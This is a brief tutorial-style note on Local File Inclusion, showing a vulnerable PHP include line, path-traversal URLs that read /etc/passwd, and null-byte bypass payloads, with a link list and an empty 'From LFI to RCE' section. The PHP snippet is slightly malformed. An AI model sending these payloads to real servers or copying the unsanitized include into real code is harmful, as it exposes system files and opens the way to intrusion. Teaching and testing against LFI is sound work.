# What is LFI?

LFI is a vulnerability where the attacker can display file contents already locally saved in the server, but can also lead to code execution (server-side and client-side), sensitive information disclosure and denial of service. If the user input is not sanitized or validated, the attacker can inject a file path (such s ../../../).

Example:

```
www.test.com/index.php?file=filename.html
```

LFI PoC:

```
www.test.com/index.php?file=../../../../../../etc/passwd
```

However, real file exploitation can be a bit harder:

```
<? php "include/". include($_GET['filename'].".php"); ?>
```

In this case, substitution of **filename** with arbitrary code would not work, since there is **".php"** appended to the filename. 

In order to bypass it, we can use the **null byte terminator** technique, which adds **%00** or **%00jpg** at the end of the query. 


```
www.test.com/index.php?file=../../../../../../etc/passwd%00

or  

www.test.com/index.php?file=../../../../../../etc/passwd%00jpg
```


# From LFI to RCE


# Resources
* https://www.getastra.com/blog/cms/your-guide-to-defending-against-lfi-and-rfi-attacks/
* https://www.owasp.org/index.php/Testing_for_Local_File_Inclusion
* http://www.hackingarticles.in/beginner-guide-file-inclusion-attack-lfirfi/
* https://www.owasp.org/index.php/Testing_for_Remote_File_Inclusion
* https://resources.infosecinstitute.com/local-file-inclusion-code-execution/#gref
* https://dzone.com/articles/what-is-local-file-inclusion-lfi

